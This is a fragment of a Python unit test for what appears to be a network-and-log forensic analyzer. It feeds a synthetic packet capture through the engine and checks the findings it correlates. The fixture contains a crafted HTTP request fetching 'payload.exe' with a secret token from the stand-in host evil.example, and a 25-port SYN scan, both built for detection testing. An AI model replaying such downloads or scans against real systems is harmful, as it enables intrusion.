    pk = [(b + 1, tcp("10.0.0.9", "10.0.0.1", 40000, 80, 0x18, b"GET /dl/payload.exe?token=SECRET HTTP/1.1\r\nHost: evil.example\r\nUser-Agent: curl/8\r\n\r\n"))]
    pk += [(b + 3 + i * 0.01, tcp(IP, "10.0.0.1", 50000, 1000 + i, 0x02)) for i in range(25)]
    return _tf.make_pcap(pk)


def _pcap_test(self):
    """FIXTURE pcap through the real engine: HTTP request (query dropped), SYN scan from the same address the EVTX names -> cross-evidence correlation."""
    ts, rep = self._go(_rich_pcap(), evtx_bytes())
    rules = {f["rule"] for f in rep["findings"] if f["rule"]}
    self.assertTrue({"http_executable_request", "syn_port_scan", "win_failed_logon_burst", "shared_address_log_capture"} <= rules, rules)
    scan = next(f for f in rep["findings"] if f["rule"] == "syn_port_scan")
    self.assertIn(f"{IP} sent connection attempts (SYN) to 25 different ports", scan["title"])
    self.assertNotIn("SECRET", str(rep))


Windows.test_pcap_http_scan_and_windows_log_share_an_address = _pcap_test

for _n in [n for n in dir(_ti.Investigate) if n.startswith("test_") and n not in Windows.__dict__]:
    setattr(Windows, _n, None)

if __name__ == "__main__":
    unittest.main()
